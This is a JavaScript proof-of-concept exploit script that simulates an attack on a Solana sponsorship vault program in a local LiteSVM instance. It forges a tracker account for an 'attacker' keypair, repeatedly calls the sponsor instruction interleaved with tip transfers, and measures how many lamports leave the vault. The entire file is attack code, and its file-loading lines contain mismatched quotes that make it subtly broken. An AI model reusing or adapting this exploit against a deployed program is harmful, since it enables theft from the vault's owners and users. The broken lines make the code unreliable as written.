const fs=require('fs'),crypto=require('crypto'),path=require('path');
const {LiteSVM,FailedTransactionMetadata}=require('litesvm');
const {PublicKey,Keypair,SystemProgram,Transaction,TransactionInstruction,ComputeBudgetProgram}=require('@solana/web3.js');
const SPONSOR=new PublicKey('sponsorKDrY6B1TXJQ5GKUdvGNSbSKRsW8UxGp82Q5Q');
const VAULT=new PublicKey('HSNvdhAEvXtNfMjE5h6qyVSQmqQ1weEhg8LFi8Z11vMn');
const SYSVAR=new PublicKey('Sysvar1nstructions1111111111111111111111111');
const TJZ=new PublicKey('TJzUUoKA3ngRDkgf6g42r2tv4uUNnf2S2mngawi61fi');
const SYS=new PublicKey('11111111111111111111111111111111');
const state=JSON.parse(fs.readFileSync('path.join(__dirname,'sponsor_vault_state.json')','utf8'));
const elf=fs.readFileSync('path.join(__dirname,'sponsor_program.elf')');
function setAcct(svm,addr,lamports,data,owner){svm.setAccount({address:addr.toBase58?addr.toBase58():addr,data:new Uint8Array(data),executable:false,lamports:BigInt(lamports),programAddress:owner.toBase58?owner.toBase58():owner,space:BigInt(data.length)});}
function lamportsOf(svm,pk){const a=svm.getAccount(pk.toBase58());return a?BigInt(a.lamports):null;}
function run(startLamports,pairs,quota){
 const svm=new LiteSVM(); svm.withSysvars(); svm.addProgram(SPONSOR.toBase58(),elf);
 const attacker=Keypair.fromSeed(Buffer.alloc(32,9));
 setAcct(svm,attacker.publicKey,BigInt(startLamports),Buffer.alloc(0),SYS);
 setAcct(svm,VAULT,BigInt(state.vault.lamports),Buffer.from(state.vault.data_hex,'hex'),SPONSOR);
 const [tracker,bump]=PublicKey.findProgramAddressSync([Buffer.from('sponsorship_tracker'),attacker.publicKey.toBuffer()],SPONSOR);
 const tdata=Buffer.alloc(36); attacker.publicKey.toBuffer().copy(tdata,0); tdata.writeUInt16LE(quota,32); tdata[34]=bump; tdata[35]=0;
 setAcct(svm,tracker,1_141_440n,tdata,SPONSOR); setAcct(svm,TJZ,1n,Buffer.alloc(0),SYS);
 const ap=attacker.publicKey; const ixs=[ComputeBudgetProgram.setComputeUnitLimit({units:400000})];
 for(let i=0;i<pairs;i++){
  ixs.push(new TransactionInstruction({programId:SPONSOR,keys:[{pubkey:ap,isSigner:true,isWritable:true},{pubkey:VAULT,isSigner:false,isWritable:true},{pubkey:tracker,isSigner:false,isWritable:true},{pubkey:SYSVAR,isSigner:false,isWritable:false}],data:Buffer.from([3])}));
  ixs.push(SystemProgram.transfer({fromPubkey:ap,toPubkey:TJZ,lamports:1_000_000}));
 }
 const tx=new Transaction({feePayer:ap,recentBlockhash:svm.latestBlockhash()}).add(...ixs); tx.sign(attacker);
 const preA=lamportsOf(svm,ap),preV=lamportsOf(svm,VAULT);
 const res=svm.inner.sendLegacyTransaction(tx.serialize());
 let err=null; if(res instanceof FailedTransactionMetadata || (res&&typeof res.err==='function')){err=String(res.err());}
 const postA=lamportsOf(svm,ap),postV=lamportsOf(svm,VAULT);
 return {start:startLamports,pairs,err,preA:String(preA),postA:String(postA),deltaA:String(postA!==null&&preA!==null?postA-preA:0n),vaultDelta:String(postV-preV),tip:lamportsOf(svm,TJZ)?.toString()};
}
const out=[];
for(const [bal,pairs] of [[770880,25],[770879,25],[890880,1],[890880,25],[1000000,25]]){
 const r=run(bal,pairs,25); out.push(r); console.log(JSON.stringify(r));
}

